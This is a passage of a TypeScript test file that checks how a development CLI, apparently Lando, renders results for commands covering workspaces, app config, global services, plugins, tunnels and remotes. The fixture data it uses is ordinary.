import { describe, expect, test } from "bun:test";
import { displayWidth, stripAnsi } from "@lando/renderer/console-layout";
import { createBufferedRendererIO } from "@lando/renderer/io";
import { renderer as landoRenderer } from "@lando/renderer-lando";
import { redactValueWithPolicy, structuralRedaction } from "@lando/sdk/command-result";
import {
  AbsolutePath,
  AppId,
  PortNumber,
  ServiceName,
  type TemplateDescription,
  type TemplatePlanResult,
} from "@lando/sdk/schema";
import { createRedactor } from "@lando/sdk/secrets";
import { Renderer } from "@lando/sdk/services";
import { uiCallout, uiDiff, uiDocument, uiKv, uiRows, uiText } from "@lando/sdk/ui";
import { Effect, Layer, Schema } from "effect";

import { builtInCommandEntries } from "../../src/cli/built-in-command-registry.ts";
import { appConfigSpec } from "../../src/cli/command-specs/app-config.ts";
import { appTrustSpec } from "../../src/cli/command-specs/app-trust.ts";
import {
  workspaceBudgetSpec,
  workspaceCreateSpec,
  workspaceExportSpec,
  workspaceFetchSpec,
  workspaceListSpec,
  workspaceRemoveSpec,
  workspaceStartSpec,
  workspaceStatusSpec,
  workspaceStopSpec,
} from "../../src/cli/command-specs/apps-workspace.ts";
import { metaConfigSpec, renderUpdateResult } from "../../src/cli/command-specs/meta-basic.ts";
import { metaGlobalConfigSpec } from "../../src/cli/command-specs/meta-global.ts";
import { templateTrustSpec } from "../../src/cli/command-specs/template-trust.ts";
import {
  describeSpec as templatesDescribeSpec,
  listSpec as templatesListSpec,
} from "../../src/cli/command-specs/templates.ts";
import { renderAgentSkillsResult } from "../../src/cli/commands/agent-skills.ts";
import { renderAppCacheRefreshResult } from "../../src/cli/commands/app-cache-refresh.ts";
import {
  AppConfigResultSchema,
  presentAppConfigResult,
  renderAppConfigResult,
} from "../../src/cli/commands/app-config.ts";
import { renderAppConfigExplainResult } from "../../src/cli/commands/app-config-explain-output.ts";
import { renderConfigLintResult } from "../../src/cli/commands/app-config-lint.ts";
import { renderAppConfigMigrateResult } from "../../src/cli/commands/app-config-migrate-output.ts";
import { renderConfigTranslateResult } from "../../src/cli/commands/app-config-translate-output.ts";
import { renderIncludesUpdateResult } from "../../src/cli/commands/app-includes-update.ts";
import { renderIncludesVerifyResult } from "../../src/cli/commands/app-includes-verify.ts";
import { renderAppsGcReport } from "../../src/cli/commands/apps-gc.ts";
import { renderConfigResult } from "../../src/cli/commands/config.ts";
import { renderConfigKeyDescription } from "../../src/cli/commands/config-key-render.ts";
import { formatConfigValueYaml } from "../../src/cli/commands/config-yaml.ts";
import { renderCreateResult } from "../../src/cli/commands/create.ts";
import { renderDestroyAppResult } from "../../src/cli/commands/destroy.ts";
import { DOCTOR_SECTION_IDS } from "../../src/cli/commands/doctor-contract.ts";
import { makeDoctorReport, renderDoctorReport } from "../../src/cli/commands/doctor-report.ts";
import { renderInfoAppResult } from "../../src/cli/commands/info-render.ts";
import { renderInstallResult } from "../../src/cli/commands/install-result.ts";
import { renderAppsListResult } from "../../src/cli/commands/list.ts";
import { renderGlobalConfigResult } from "../../src/cli/commands/meta/global-config.ts";
import { renderGlobalDestroyResult } from "../../src/cli/commands/meta/global-destroy.ts";
import { renderGlobalListResult } from "../../src/cli/commands/meta/global-list.ts";
import { renderGlobalPolicyChangeResult } from "../../src/cli/commands/meta/global-policy.ts";
import { renderGlobalRebuildResult } from "../../src/cli/commands/meta/global-rebuild.ts";
import { renderGlobalRestartResult } from "../../src/cli/commands/meta/global-restart.ts";
import { renderGlobalStartResult } from "../../src/cli/commands/meta/global-start.ts";
import { renderGlobalStatusResult } from "../../src/cli/commands/meta/global-status.ts";
import { renderGlobalStopResult } from "../../src/cli/commands/meta/global-stop.ts";
import { renderMcpListResult } from "../../src/cli/commands/meta/mcp-list.ts";
import { renderOpenAppResult } from "../../src/cli/commands/open.ts";
import { renderPluginAddResult } from "../../src/cli/commands/plugin-add.ts";
import { renderPluginBuildResult } from "../../src/cli/commands/plugin-build.ts";
import { renderPluginLinkResult } from "../../src/cli/commands/plugin-link.ts";
import { renderPluginPublishResult } from "../../src/cli/commands/plugin-publish-render.ts";
import { renderPluginRemoveResult } from "../../src/cli/commands/plugin-remove.ts";
import { renderPluginTestResult } from "../../src/cli/commands/plugin-test.ts";
import {
  renderPluginTrustAuthoringRootResult,
  renderPluginTrustListResult,
} from "../../src/cli/commands/plugin-trust.ts";
import { renderPluginUnlinkResult } from "../../src/cli/commands/plugin-unlink.ts";
import { renderPoweroffResult } from "../../src/cli/commands/poweroff.ts";
import { renderRecipesDescribeResult, renderRecipesListResult } from "../../src/cli/commands/recipes.ts";
import {
  renderRemoteEnvListResult,
  renderRemoteListResult,
  renderRemoteMutationResult,
  renderRemoteTestResult,
  renderSyncResult,
} from "../../src/cli/commands/remote.ts";
import { renderScratchListResult } from "../../src/cli/commands/scratch.ts";
import {
  renderShareListResult,
  renderShareResult,
  renderShareStopResult,
} from "../../src/cli/commands/share.ts";
import { renderSnapshotForget, renderSnapshotGcReport } from "../../src/cli/commands/snapshots-gc.ts";
import { renderSourceGcReport } from "../../src/cli/commands/sources-gc.ts";
import { renderStopAppResult } from "../../src/cli/commands/stop.ts";
import { renderStorageListResult } from "../../src/cli/commands/storage.ts";
import { renderStoragePruneResult } from "../../src/cli/commands/storage-prune.ts";
import { presentEventCommandResult } from "../../src/cli/event-command-presentation.ts";
import { renderBuiltInHumanResult } from "../../src/cli/human-result-render.ts";
import {
  type RenderContext,
  renderUiResult,
  runWithRendererHandling,
  uiDocumentResult,
} from "../../src/cli/renderer-boundary.ts";
import { withRunOutput } from "../../src/cli/run-output.ts";
import { makeTerminalCommitter } from "../../src/cli/terminal-document.ts";
import { CliInvocation } from "../../src/runtime/invocation-context.ts";
import { renderConfigWriteResult } from "../_support/config-write-text.ts";
import { renderedText } from "../_support/rendered-text.ts";

const ESC = "\u001b";
// biome-ignore lint/suspicious/noControlCharactersInRegex: verify absence of chromatic SGR codes under monochrome mode.
const CHROMATIC_SGR = /\u001b\[(?:\d+;)*(?:3[0-7]|9[0-7]|4[0-7]|10[0-7]|38;[\d;]+|48;[\d;]+)(?:;\d+)*m/u;

const ttyCtx = (columns = 80, colorMode: RenderContext["colorMode"] = "auto"): RenderContext => ({
  mode: "lando",
  format: "text",
  columns,
  isTTY: true,
  colorMode,
});

/** Builds a panel from the masked result, as the output boundary does. */
const appConfigPanel = (
  input: Parameters<typeof presentAppConfigResult>,
  redact: (text: string) => string = (text) => text,
) => {
  const presented = presentAppConfigResult(...input);
  if (typeof presented === "string" || presented._tag !== "ResultDocument" || presented.doc === undefined)
    throw new Error("Expected a panel.");
  const masked = redactValueWithPolicy(
    { redactString: redact },
    structuralRedaction(AppConfigResultSchema),
    Schema.encodeUnknownSync(AppConfigResultSchema)(input[0]),
  );
  return { doc: presented.doc(masked, redact), plain: presented.serialize(masked, redact) };
};

const plainNonTtyCtx: RenderContext = {
  mode: "plain",
  format: "text",
  columns: 80,
  isTTY: false,
  colorMode: "auto",
};

const assertUnifiedRail = (rendered: string, width: number, compact = false): void => {
  const visible = stripAnsi(rendered);
  if (compact) {
    expect(visible).not.toContain("╭─ ");
    expect(visible).not.toContain("╰─");
    expect(visible).toMatch(/^[✓!✗·◌–] /u);
  } else {
    expect(visible).toContain("╭─ ");
    expect(visible).toContain("╰─");
  }
  expect(visible).not.toMatch(/[╮╯┤]/u);
  expect(visible).not.toMatch(/\[(OK|WARN|FAIL|SKIP|INFO)\]/u);
  for (const line of rendered.split("\n")) {
    expect(displayWidth(line)).toBeLessThanOrEqual(width);
  }
};

const describedGitTemplate = {
  status: "described",
  template: { id: "site", version: "1.0.0", title: "Site", description: "A starter page" },
  source: { kind: "git", url: "https://example.test/starters.git", commit: "a".repeat(40), subdir: "site" },
  target: "new",
  questions: [{ name: "title", type: "text", message: "Page title", flag: "title", address: "title" }],
  values: { slug: "{{ lower(answers.title) }}" },
  steps: [{ id: "site-files", files: { directory: "files" } }, { message: "Site ready" }],
  files: [
    { path: "README.md", action: "render" },
    { path: "icon.png", action: "copy" },
  ],
  approval: { requirement: "trust", trustReasons: ["host-exposure"], items: [{ kind: "files" }] },
  requires: { lando: ">=4", plugins: ["@acme/lando-plugin-search"] },
} as const satisfies TemplateDescription;

const surfaces: ReadonlyArray<{
  readonly name: string;
  readonly compact?: boolean;
  readonly dataHeadings?: readonly string[];
  readonly render: (ctx?: RenderContext) => string;
}> = [
  {
    name: "apps:workspace:budget",
    render: (ctx) =>
      renderedText(
        workspaceBudgetSpec.render?.(
          {
            source: "configured",
            budget: { cpus: 4, memoryBytes: 8 * 1024 ** 3 },
            claimed: { cpus: 1, memoryBytes: 2 * 1024 ** 3 },
            overcommitted: false,
            headroom: {
              detectedCpus: 8,
              detectedMemoryBytes: 16 * 1024 ** 3,
              availableMemoryBytes: 10 * 1024 ** 3,
              effectiveAvailableMemoryBytes: 10 * 1024 ** 3,
              loadAverage1m: 0.75,
            },
          },
          undefined,
          ctx,
        ),
        ctx,
      ) ?? "",
  },
  {
    name: "apps:workspace:create (--dry-run)",
    render: (ctx) =>
      renderedText(
        workspaceCreateSpec.render?.(
          {
            mode: "local",
            chosen: "local",
            candidates: [
              {
                machine: "local",
                verdict: "fits",
                reason: "fits",
                budget: { cpus: 4, memoryBytes: 8 * 1024 ** 3 },
                claimed: { cpus: 1, memoryBytes: 2 * 1024 ** 3 },
                reclaimable: { cpus: 0, memoryBytes: 0 },
                requested: { cpus: 1, memoryBytes: 2 * 1024 ** 3, enforcement: "pending" },
                headroom: {
                  detectedCpus: 8,
                  detectedMemoryBytes: 16 * 1024 ** 3,
                  availableMemoryBytes: 10 * 1024 ** 3,
                  effectiveAvailableMemoryBytes: 10 * 1024 ** 3,
                },
              },
            ],
          },
          undefined,
          ctx,
        ),
        ctx,
      ) ?? "",
  },
  ...(
    [
      ["create", workspaceCreateSpec],
      ["start", workspaceStartSpec],
      ["stop", workspaceStopSpec],
    ] as const
  ).map(([method, spec]) => ({
    name: spec.id,
    render: (ctx?: RenderContext) =>
      renderedText(
        spec.render?.(
          {
            requestId: "req_1",
            workspaceId: "ws_1",
            method,
            delivery: "settled",
            machine: { alias: "local", installationId: "inst_local" },
            workspace: {
              workspaceId: "ws_1",
              name: "fix-cart",
              project: "project_1",
              machine: "local",
              state: method === "stop" ? "stopped" : "running",
              generation: 1,
              trust: "none-required",
              commit: "a".repeat(40),
              branch: "fix-cart",
              services: ["appserver", "database"],
              ...(method === "stop"
                ? {}
                : {
                    claim: {
                      cpus: 0.125,
                      memoryBytes: 256 * 1024 ** 2,
                      enforcement: "advisory" as const,
                      enforcementReason: "not-applied" as const,
                    },
                    routes: ["https://shop--fix-cart-3f2a9c1e.lndo.site"],
                  }),
              expired: false,
              fresh: false,
              observedAt: "2026-12-29T10:00:00.000Z",
              directory: "/tmp/shop.workspaces/fix-cart-3f2a9c1e",
            },
            completed:
              method === "create" ? ["checkout", "activate"] : [method === "stop" ? "stop" : "activate"],
            next: [],
          },
          undefined,
          ctx,
        ),
        ctx,
      ) ?? "",
  })),
  {
    name: "apps:workspace:remove",
    render: (ctx) =>
      renderedText(
        workspaceRemoveSpec.render?.(
          {
            workspaceId: "ws_1",
            ref: "refs/lando/workspaces/fix-cart-3f2a9c1e",
            kept: [],
            removed: ["/tmp/shop.workspaces/fix-cart-3f2a9c1e", "volume shop_database"],
          },
          undefined,
          ctx,
        ),
        ctx,
      ) ?? "",
  },
  {
    name: "apps:workspace:export",
    render: (ctx) =>
      renderedText(
        workspaceExportSpec.render?.(
          {
            path: "/tmp/cart.patch",
            baseCommit: "a".repeat(40),
            headCommit: "b".repeat(40),
            sha256: "c".repeat(64),
            bytes: 123,
            complete: false,
            omitted: [{ path: "notes.txt", reason: "untracked" }],
          },
          undefined,
          ctx,
        ),
        ctx,
      ) ?? "",
  },
  {
    name: "apps:workspace:fetch",
    render: (ctx) =>
      renderedText(
        workspaceFetchSpec.render?.(
          {
            workspaceId: "ws_1",
            projectRoot: "/tmp/shop",
            baseCommit: "a".repeat(40),
            headCommit: "b".repeat(40),
            previousCommit: "c".repeat(40),
            commits: 2,
            ref: "refs/lando/workspaces/fix-cart-3f2a9c1e",
            kept: [],
            failed: [
              {
                name: "refs/heads/spike",
                commit: "d".repeat(40),
                reason: `Git rejects it: object ${"d".repeat(40)}: missingEmail: invalid author line`,
              },
            ],
            left: 1,
          },
          undefined,
          ctx,
        ),
        ctx,
      ) ?? "",
  },
  {
    name: "apps:workspace:list",
    render: (ctx) =>
      renderedText(
        workspaceListSpec.render?.(
          {
            workspaces: [
              {
                workspaceId: "ws_1",
                name: "fix-cart",
                project: "project_1",
                machine: "local",
                state: "running",
                generation: 1,
                commit: "a".repeat(40),
                branch: "fix-cart",
                fresh: true,
                observedAt: "2026-12-29T10:00:00.000Z",
                expired: false,
                pendingRequests: [],
              },
            ],
          },
          undefined,
          ctx,
        ),
        ctx,
      ) ?? "",
  },
  {
    name: "apps:workspace:status",
    render: (ctx) =>
      renderedText(
        workspaceStatusSpec.render?.(
          {
            workspaceId: "ws_1",
            workspace: {
              workspaceId: "ws_1",
              name: "fix-cart",
              project: "project_1",
              machine: "local",
              state: "stopped",
              reason: "approval-required",
              generation: 1,
              commit: "a".repeat(40),
              branch: "fix-cart",
              fresh: true,
              observedAt: "2026-12-29T10:00:00.000Z",
              expired: false,
              directory: "/tmp/shop.workspaces/fix-cart-3f2a9c1e",
            },
            next: [
              {
                kind: "inspect",
                id: "apps:workspace:status",
                args: { workspace: "ws_1" },
                flags: {},
                on: "client",
                reason: "learn-outcome",
              },
            ],
          },
          undefined,
          ctx,
        ),
        ctx,
      ) ?? "",
  },
  {
    name: "apps:list",
    render: (ctx) =>
      renderAppsListResult(
        {
          apps: [
            {
              appId: "demo",
              appName: "demo",
              providerId: "lando",
              appRoot: "/tmp/demo",
              services: ["web"],
              status: "active",
            },
          ],
          inventoryFailures: [],
        },
        "table",
        ctx,
      ),
  },
  {
    name: "app:stop",
    render: (ctx) =>
      renderStopAppResult({ app: "demo", outcome: "stopped", servicesStopped: ["web"], containers: [] }, ctx),
  },
  {
    name: "app:destroy",
    render: (ctx) =>
      renderDestroyAppResult(
        {
          app: "demo",
          outcome: "destroyed",
          servicesDestroyed: ["web"],
          dataVolumesRemoved: false,
          cacheVolumesRemoved: false,
          snapshotsRemoved: 0,
          containers: [],
        },
        ctx,
      ),
  },
  {
    name: "apps:poweroff",
    render: (ctx) =>
      renderPoweroffResult(
        {
          apps: [
            {
              kind: "user",
              appId: "demo",
              appRoot: "/tmp/demo",
              providerId: "lando",
              outcome: "stopped",
              servicesStopped: ["web"],
            },
          ],
          keptGlobalApp: true,
          keptScratchApps: 0,
          backgroundServices: { stopped: [], notStopped: [] },
        },
        ctx,
      ),
  },
  {
    name: "apps:gc",
    render: (ctx) =>
      renderAppsGcReport(
        {
          prune: false,
          candidates: [],
          scans: [],
          roots: [],
          completedJournalsRemoved: 0,
          unreadableJournals: [],
          unreadableRecords: [],
          unattributableRecords: 0,
          orphanedDataRoots: [],
          orphanScans: [],
          orphans: [],
          runtimeStorage: [],
          runtimeStorageScans: [],
          runtimeStorageOutcomes: [],
          unmatchedApprovals: [],
        },
        undefined,
        ctx,
      ),
  },
  {
    name: "app:info",
    render: (ctx) =>
      renderInfoAppResult(
        {
          app: "demo",
          services: [
            {
              app: "demo",
              service: "web",
              type: "node:22",
              api: 4,
              primary: true,
              provider: "lando",
              status: "running",
              connections: [],
              routes: [],
            },
          ],
        },
        ctx,
      ),
  },
  {
    name: "app:storage:list",
    render: (ctx) =>
      renderStorageListResult(
        {
          app: "demo",
          stores: [],
          unused: { observed: true, volumes: [] },
        },
        undefined,
        ctx,
      ),
  },
  {
    name: "app:storage:prune",
    render: (ctx) =>
      renderStoragePruneResult(
        {
          app: "demo",
          containersRemoved: [],
          removed: [],
          skipped: [],
        },
        undefined,
        ctx,
      ),
  },
  {
    name: "app:open",
    render: (ctx) =>
      renderOpenAppResult(
        {
          app: "demo",
          targets: [
            { service: "web", hostname: "demo.lndo.site", scheme: "https", url: "https://demo.lndo.site" },
          ],
          launch: "printed",
        },
        ctx,
      ),
  },
  {
    name: "app:cache:refresh",
    render: (ctx) =>
      renderAppCacheRefreshResult(
        {
          app: "demo",
          commandsCompiled: 2,
          services: [{ service: "web", type: "node" }],
          unavailableTasks: [],
        },
        ctx,
      ),
  },
  {
    name: "app:share",
    render: (ctx) =>
      renderShareResult(
        {
          id: "tun-1",
          app: AppId.make("demo"),
          provider: "cloudflared",
          target: { _tag: "service", service: ServiceName.make("web"), port: PortNumber.make(80) },
          publicUrl: "https://demo.trycloudflare.com",
          status: "ready",
          detached: false,
          startedAt: "2026-12-17T00:00:00.000Z",
        },
        "text",
        ctx,
      ),
  },
  {
    name: "app:share:list",
    render: (ctx) => renderShareListResult([], "text", ctx),
  },
  {
    name: "app:share:stop",
    compact: true,
    render: (ctx) => renderShareStopResult({ sessionId: "tun-1" }, "text", ctx),
  },
  {
    name: "app:remote:list",
    render: (ctx) => renderRemoteListResult([{ name: "prod", config: { source: "ssh" } }], "text", ctx),
  },
  {
    name: "app:remote:add",
    compact: true,
    render: (ctx) =>
      renderRemoteMutationResult(
        { app: "demo", remote: "prod", file: "/tmp/demo/lando.yml", config: { source: "ssh" } },
        "added",
        "text",
        ctx,
      ),
  },
  {
    name: "app:remote:test",
    compact: true,
    render: (ctx) => renderRemoteTestResult({ ok: true, env: "prod", message: "connected" }, "text", ctx),
  },
  {
    name: "app:remote:env:list",
    render: (ctx) => renderRemoteEnvListResult([{ id: "prod", default: true }], "text", ctx),
  },
  {
    name: "app:pull",
    render: (ctx) =>
      renderSyncResult(
        { direction: "pull", remote: "prod", env: "live", datasets: ["database"], changed: true },
        "text",
        ctx,
      ),
  },
  {
    name: "app:includes:update",
    render: (ctx) =>
      renderIncludesUpdateResult(
        {
          lockfilePath: "/tmp/demo/.lando.lock.yml",
          entries: [],
          removed: [],
          drift: false,
          wrote: false,
          checkMode: false,
          noNetwork: false,
          requestedSources: [],
        },
        "text",
        ctx,
      ),
  },
  {
    name: "app:includes:verify",
    render: (ctx) =>
      renderIncludesVerifyResult(
        {
          lockfilePath: "/tmp/demo/.lando.lock.yml",
          entries: [],
          mismatches: [],
          failures: [],
          ok: true,
        },
        "text",
        ctx,
      ),
  },
  {
    name: "app:agent:skills:install",
    render: (ctx) =>
      renderAgentSkillsResult(
        {
          verb: "install",
          appRoot: "/tmp/demo",
          entries: [{ id: "lando", path: ".agents/lando.md", action: "create" }],
        },
        ctx,
      ),
  },
  {
    name: "app:config (resolved)",
    render: (ctx) =>
      renderAppConfigResult(
        {
          app: "demo",
          source: "resolved",
          landofile: {
            name: "demo",
            recipe: {
              id: "lamp",
              version: "1.0.0",
              producer: {
                sourceKind: "bundled",
                packageName: "@lando/recipe-lamp",
                recipeId: "lamp",
                manifestVersion: "1.0.0",
                contentDigest: `sha256:${"a".repeat(64)}`,
              },
              options: {},
            },
            services: { [ServiceName.make("appserver")]: { type: "php:8.3" } },
          },
          sources: [{ id: "user:corp.yml", sha256: "a".repeat(64) }],
          hostEvents: [
            { event: "post-start", index: 0, step: "echo hi", status: "active" },
            {
              event: "post-start",
              index: 1,
              step: { cmd: "echo skip", service: "db" },
              status: "skipped",
              reason: "service db is not in the plan",
            },
          ],
        },
        "table",
        ctx,
      ),
  },
  {
    name: "app:config --source=merged",
    render: (ctx) =>
      renderAppConfigResult(
        {
          source: "merged",
          app: "demo",
          landofile: { name: "demo", services: { [ServiceName.make("web")]: { type: "node:22" } } },
        },
        "table",
        ctx,
      ),
  },
  {
    name: "app:config --source=raw",
    dataHeadings: ["canonical · yaml", "local · yaml"],
    render: (ctx) =>
      renderAppConfigResult(
        {
          source: "raw",
          layers: [
            {
              layer: "canonical",
              file: "/tmp/demo/.lando.yml",
              form: "yaml",
              document: { name: "demo", services: { web: { type: "node:22" } } },
            },
            {
              layer: "local",
              file: "/tmp/demo/.lando.local.yml",
              form: "yaml",
              document: { services: { web: { xdebug: true } } },
            },
          ],
        },
        "table",
        ctx,
      ),
  },
  {
    name: "app:config --source=raw --path",
    dataHeadings: ["canonical · yaml", "local · yaml"],
    render: (ctx) =>
      renderAppConfigResult(
        {
          source: "raw",
          path: "services.web",
          layers: [
            {
              layer: "canonical",
              file: "/tmp/demo/.lando.yml",
              form: "yaml",
              document: { type: "node:22" },
            },
            {
              layer: "local",
              file: "/tmp/demo/.lando.local.yml",
              form: "yaml",
            },
          ],
        },
        "table",
        ctx,
      ),
  },
  {
    name: "app:config:describe",
    render: (ctx) =>
      renderConfigKeyDescription(
        {
          key: "name",
          summary: "string",
          description: "App name.",
          default: "demo",
          schema: { type: "string" },
        },
        "Landofile",
        ctx,
      ),
  },
  {
    name: "app:config:set",
    compact: true,
    render: (ctx) =>
      renderConfigWriteResult(
        {
          file: "/tmp/demo/lando.yml",
          subcommand: "set",
          key: "name",
          changed: true,
          editSavedLabel: "Landofile",
        },
        ctx,
      ) ?? "",
  },
  {
    name: "app:config:explain",
    render: (ctx) =>
      renderAppConfigExplainResult(
        {
          landofilePath: "/tmp/demo/lando.yml",
          form: "declarative",
          comparison: { status: "matched", snapshotVersion: "1.0.0" },
          bounds: { _tag: "complete" },
          services: [],
          options: [],
        },
        ctx,
      ),
  },
  {
    name: "app:config:lint",
    render: (ctx) =>
      renderConfigLintResult(
        {
          app: "demo",
          file: "/tmp/demo/lando.yml",
          landofile: "/tmp/demo/lando.yml",
          valid: true,
          violations: [],
        },
        (s) => s,
        ctx,
      ),
  },
  {
    name: "app:config:migrate",
    render: (ctx) =>
      renderAppConfigMigrateResult(
        {
          mode: "dry-run",
          status: "no-op",
          landofilePath: "/tmp/demo/lando.yml",
          noMutation: "already-current",
          edges: [],
          next: "",
        },
        ctx,
      ),
  },
  {
    name: "app:config:translate --list",
    render: (ctx) =>
      renderConfigTranslateResult(
        {
          mode: "list",
          translators: [{ id: "lando3", inputKinds: [".lando.yml"], summary: "Translate Lando 3" }],
        },
        "yaml",
        ctx,
      ),
  },
  {
    name: "meta:global:config (generated)",
    render: (ctx) =>
      renderGlobalConfigResult(
        {
          app: "global",
          source: "global",
          materialized: true,
          distLandofile: "/tmp/data/global/.lando.dist.yml",
          userLandofile: "/tmp/data/global/.lando.yml",
          paths: {
            root: AbsolutePath.make("/tmp/data/global"),
            distLandofile: AbsolutePath.make("/tmp/data/global/.lando.dist.yml"),
            userLandofile: AbsolutePath.make("/tmp/data/global/.lando.yml"),
          },
          landofile: {
            name: "global",
            services: { [ServiceName.make("proxy")]: { type: "traefik" } },
          },
        },
        "table",
        ctx,
      ),
  },
  {
    name: "meta:global:config (not installed)",
    render: (ctx) =>
      renderGlobalConfigResult(
        {
          app: "global",
          source: "global",
          materialized: false,
          distLandofile: "/tmp/data/global/.lando.dist.yml",
          userLandofile: "/tmp/data/global/.lando.yml",
          paths: {
            root: AbsolutePath.make("/tmp/data/global"),
            distLandofile: AbsolutePath.make("/tmp/data/global/.lando.dist.yml"),
            userLandofile: AbsolutePath.make("/tmp/data/global/.lando.yml"),
          },
          landofile: { name: "global", services: {} },
        },
        "table",
        ctx,
      ),
  },
  {
    name: "meta:global:start",
    render: (ctx) =>
      renderGlobalStartResult(
        {
          app: "global",
          servicesStarted: [{ name: "proxy", state: "running", connections: [], routes: [] }],
        },
        ctx,
      ),
  },
  {
    name: "meta:global:stop",
    render: (ctx) =>
      renderGlobalStopResult(
        { app: "global", outcome: "stopped", materialized: true, servicesStopped: ["proxy"], containers: [] },
        ctx,
      ),
  },
  {
    name: "meta:global:restart",
    render: (ctx) =>
      renderGlobalRestartResult(
        {
          app: "global",
          servicesStarted: [{ name: "proxy", state: "running", connections: [], routes: [] }],
        },
        ctx,
      ),
  },
  {
    name: "meta:global:rebuild",
    render: (ctx) =>
      renderGlobalRebuildResult(
        {
          app: "global",
          materialized: true,
          servicesRebuilt: [{ name: "proxy", state: "running", connections: [], routes: [] }],
        },
        ctx,
      ),
  },
  {
    name: "meta:global:destroy",
    render: (ctx) =>
      renderGlobalDestroyResult(
        {
          app: "global",
          outcome: "destroyed",
          materialized: true,
          servicesDestroyed: ["proxy"],
          dataVolumesRemoved: false,
          cacheVolumesRemoved: false,
        },
        ctx,
      ),
  },
  {
    name: "meta:plugin:add",
    render: (ctx) =>
      renderPluginAddResult(
        {
          pluginName: "@lando/demo",
          pluginVersion: "1.0.0",
          trustName: "@lando/demo",
          pluginsRoot: "/tmp/plugins",
          entry: "/tmp/plugins/@lando/demo",
          trustSource: "flag",
          trustScope: "persistent",
        },
        ctx,
      ),
  },
  {
    name: "meta:plugin:build",
    render: (ctx) =>
      renderPluginBuildResult(
        {
          pluginName: "@lando/demo",
          pluginRoot: "/tmp/demo",
          entrypoints: ["src/index.ts"],
          outputs: ["dist/index.js"],
          exitCode: 0,
        },
        ctx,
      ),
  },
  {
    name: "meta:plugin:link",
    render: (ctx) =>
      renderPluginLinkResult(
        { pluginName: "@lando/demo", linkedPath: "/tmp/demo", registryEntry: "/tmp/plugins/@lando/demo" },
        ctx,
      ),
  },
  {
    name: "meta:plugin:publish",
    render: (ctx) =>
      renderPluginPublishResult(
        {
          pluginName: "@lando/demo",
          pluginRoot: "/tmp/demo",
          registry: "https://registry.npmjs.org",
          tag: "latest",
          packageContents: ["dist/index.js"],
          dryRun: true,
          rebuilt: false,
          tested: true,
          published: false,
          exitCode: 0,
        },
        ctx,
      ),
  },
  {
    name: "meta:plugin:remove",
    compact: true,
    render: (ctx) =>
      renderPluginRemoveResult({ pluginName: "@lando/demo", removed: true, trustStatus: "none" }, ctx),
  },
  {
    name: "meta:plugin:test",
    render: (ctx) =>
      renderPluginTestResult(
        { pluginName: "@lando/demo", pluginRoot: "/tmp/demo", argv: ["test"], exitCode: 0 },
        ctx,
      ),
  },
  {
    name: "meta:plugin:trust list",
    render: (ctx) =>
      renderPluginTrustListResult(
        { kind: "list", trustedPlugins: ["@lando/demo"], trustedAuthoringRoots: [] },
        ctx,
      ),
  },
  {
    name: "meta:plugin:unlink",
    compact: true,
    render: (ctx) =>
      renderPluginUnlinkResult(
        { pluginName: "@lando/demo", registryEntry: "/tmp/plugins/@lando/demo", action: "removed" },
        ctx,
      ),
  },
  {
    name: "meta:recipes:list",
    render: (ctx) =>
      renderRecipesListResult(
        { recipes: [{ id: "lamp", title: "LAMP", description: "Apache, MySQL, PHP" }] },
        ctx,
      ),
  },
  {
    name: "meta:recipes:describe",
    render: (ctx) =>
      renderRecipesDescribeResult(
        {
          id: "lamp",
          title: "LAMP",
          description: "Apache, MySQL, PHP",
          version: "1.0.0",
          source: "bundled:lamp",
          tags: ["php"],
          prompts: [],
          files: ["lando.yml"],
          initializable: true,
          readiness: "ready",
          conflicts: [],
          missingAnswers: [],
          historyEligible: true,
        },
        ctx,
      ),
  },
  {
    name: "app:trust",
    compact: true,
    render: (ctx) =>
      renderedText(appTrustSpec.render({ appRoot: "/tmp/demo", action: "revoked", items: [] }), ctx) ?? "",
  },
  {
    name: "apps:scratch:list",
    render: (ctx) =>
      renderScratchListResult(
        [
          {
            id: "scratch-demo",
            app: {
              kind: "scratch",
              id: "scratch-demo",
              root: AbsolutePath.make("/tmp/scratch/demo"),
            },
            source: { kind: "recipe", ref: "lamp" },
            mode: "full",
            created: "2026-12-18T00:00:00.000Z",
            status: "attached",
          },
        ],
        "table",
        ctx,
      ),
  },
  {
    name: "meta:global:enable",
    render: (ctx) =>
      renderGlobalPolicyChangeResult(
        {
          dryRun: false,
          operation: "enable",
          revision: 2,
          policySaved: true,
          contributions: ["proxy"],
          plugins: ["@lando/proxy-traefik"],
          states: [],
          servicesRemoved: [],
          pending: [],
          impact: {
            desired: "enabled",
            policyChanges: true,
            contributions: ["proxy"],
            plugins: ["@lando/proxy-traefik"],
            dependencyBlockers: [],
            consumers: [],
            allowDisruption: false,
            routes: [],
            volumes: "retained",
            uncertainties: [],
            validationErrors: [],
          },
        },
        ctx,
      ),
  },
  {
    name: "meta:doctor",
    dataHeadings: DOCTOR_SECTION_IDS,
    render: (ctx) =>
      renderDoctorReport(
        makeDoctorReport({
          checks: [
            {
              section: "provider",
              name: "selected-provider",
              severity: "warn",
              status: "warn",
              context: {},
              solutions: [],
            },
          ],
          skipped: [{ section: "app-listeners", reason: "Runtime idle" }],
        }),
        ctx,
      ),
  },
  {
    name: "meta:global:list",
    render: (ctx) =>
      renderGlobalListResult(
        {
          revision: 1,
          services: [
            {
              id: "proxy",
              plugin: "@lando/proxy-traefik",
              enabled: true,
              state: "enabled",
              source: "default",
              capabilitySource: "declared",
              requiredServices: [],
              dependencyEvidence: "resolved",
              reasons: [],
              commands: [],
              summary: "Local reverse proxy",
            },
          ],
          retainedPolicies: [],
          diagnostics: [],
        },
        ctx,
      ),
  },
  {
    name: "meta:global:status",
    render: (ctx) =>
      renderGlobalStatusResult(
        {
          app: "global",
          materialized: true,
          policyState: "available",
          runtimeState: "available",
          services: [],
          pending: [],
          diagnostics: [],
        },
        "table",
        ctx,
      ),
  },
  {
    name: "meta:mcp --list",
    render: (ctx) =>
      renderMcpListResult(
        {
          tools: [
            {
              id: "app:info",
              source: "core",
              summary: "Show app connection information",
            },
          ],
          diagnostics: [],
        },
        ctx,
      ),
  },
  {
    name: "meta:plugin:trust-authoring-root",
    compact: true,
    render: (ctx) =>
      renderPluginTrustAuthoringRootResult({ kind: "authoring-root", path: "/tmp/plugins" }, ctx),
  },
  {
    name: "meta:config (view)",
    render: (ctx) =>
      renderConfigResult(
        {
          format: "table",
          raw: {
            telemetry: { enabled: false },
            hostEvents: { "post-start": ["echo hi"] },
          },
        },
        ctx,
      ),
  },
  {
    name: "meta:config (telemetry)",
    render: (ctx) =>
      renderConfigResult(
        {
          subcommand: "telemetry",
          format: "table",
          telemetry: { enabled: false, source: "default" },
        },
